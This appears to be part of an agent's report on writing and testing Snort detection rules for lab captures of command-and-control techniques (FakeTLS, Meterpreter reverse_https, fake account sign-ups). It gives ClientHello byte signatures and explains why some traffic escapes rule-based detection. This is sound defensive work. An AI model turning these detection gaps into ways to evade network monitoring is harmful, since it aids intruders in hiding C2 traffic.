- **v3 re-test:** the trace was regenerated again (v3) with a ClientHello byte-faithful to FakeTLS client.c @a8895ce: the fixed 103-byte extension template, an SNI from client.c's list, and glibc rand() seeded with srand(time(0)). v3 sha256 is b88e47d059ed7b6b59c9a18b71fb7c5db849b5d24ef9b310ce9991f004c550ce (29 frames, cyberlab verify 10 checks ok). Same benign set as before. **RESULT PASS:** 1 alert on v3; 0 on every benign trace and on the extra. Step 1's cipher-list bytes (`00 08 13 02 13 03 13 01 00 ff 01 00`) are client.c's own `cv_el_p3`, so the rule needed no change.
- **Rule unchanged:** the rule never used the zero bytes. Its constants are the fixed layout bytes and the 0x0343 record length, and the alert content is not depth-anchored, so it matches the coalesced records. 1091540 and helpers 1091541/1091542 stay at rev 1.

## No-rule captures

**T1573.002-Encrypted_Channel-SSL** (Metasploit + OpenSSL, SSL): no rule.
- **The attack:** Meterpreter reverse_https wraps the C2 in a genuine TLS session (`reverse_https.rb`), so the application data is real encrypted TLS.
- **What is left in cleartext:** only (a) the ClientHello, which in the lab carries no SNI because the stager connects to an IP, and (b) the server's certificate. Metasploit's rex-socket `ssl_generate_certificate` builds a certificate with generated `/C=US/ST/L/O/CN` subject and issuer fields (https://raw.githubusercontent.com/rapid7/rex-socket/master/lib/rex/socket/ssl.rb, fetched this run). The lab cert is instead O="Internet Widgits Pty Ltd" (OpenSSL's placeholder, cf. ET POLICY 2011539).
- **Why a cert rule fails:** the g3-tls-c2 benign trace is served with the **same** certificate, so any certificate rule fires on the lab benign and fails the gate. Real benign TLS would be CA-signed, but I did not tune around the lab's own benign.
- **Why an SNI-absence rule fails:** Snort 3.7.3 has no TLS SNI or certificate buffer (`snort.sh buffers ssl` → "no buffer matches"), and a text rule cannot walk the extension list to prove the absence of `server_name`. The only byte-level difference from the lab benign is the Python ssl extension order, which is a lab artifact.
- **Conclusion:** no defensible signal. Also confirmed: no G3 rule fires on msf-tls.pcap.

**T1585.001-Establish_Accounts-TCP** (create social media accounts on Facebook, GitHub, Microsoft): no rule.
- **The attack:** on the wire, an adversary creating a persona account is an ordinary sign-up form post to the provider. In reality it is HTTPS, so only the SNI github.com, facebook.com or live.com is visible: the same as any user visiting those sites.
- **The lab:** it shows it as cleartext POST /signup with brand Host headers, which is a lab convenience, not how the providers work. A rule on those requests would detect the lab, not the technique.
- **Why cloud SNI got a rule and this did not:** for T1537/T1567.002 the SNI *is* the transfer channel, and "data to personal cloud storage" is an accepted policy alert class. Contacting a social site is the baseline behaviour of nearly every user, so a presence rule would alert on all web users.

## Deviations
- **Multi-rule capture files:** they were tested per sid from `rules-tested/<sid>.rules` copies on the DGX, because test_rule.sh allows one alerting rule per file. The deliverable files are unchanged.
- **verify.json mirror:** for `traces/g3-*`, `<mode>.verify.json` was copied as `verify.json` into a mirror dir (same content, no new checks claimed).
- **Profiles:** `--profiles rule-test` was run for one rule per lab (1091520, 1091540, 1091545, 1091555), from the lab `out/` dirs, and all gave RESULT PASS. The other rules share those labs' capture path.
- **Step 7 (register_test.sh, regression.sh) not run:** blind-writer scope is rules + evidence only, with no git-state change.
- **Shared lab dirs touched by `--profiles`:** test_rule.sh `--profiles rule-test` re-ran `cyberlab profile` inside the lab builders' `labs/G3/{g3-http-c2,g3-faketls,g3-xmrig-stratum,g3-tls-c2}/out/profiles/` at 09:58. The profiled pcaps are byte-identical to the builders' copies (e.g. checksum-bad/attack.pcap sha256 fc93e2beac1d… in both), but the `*.profile.json` files were rewritten (762 vs 738 bytes, new timestamps). `traces/g3-*/profiles/` is untouched.
- **Re-run on final files:** after the last comment edits, all 11 gates and the full cross matrix were re-run from the final rule files, with identical results.
- **Container labels:** my tshark containers carried the label `attack-us26-b3-snort-g3`. The Snort containers are started by `snort.sh` (one `--rm` container per replay, run sequentially), which sets no label. At most 1–2 of my containers ran at a time.
- **CAPEC:** not looked up (optional), so the References lines have no CAPEC part.
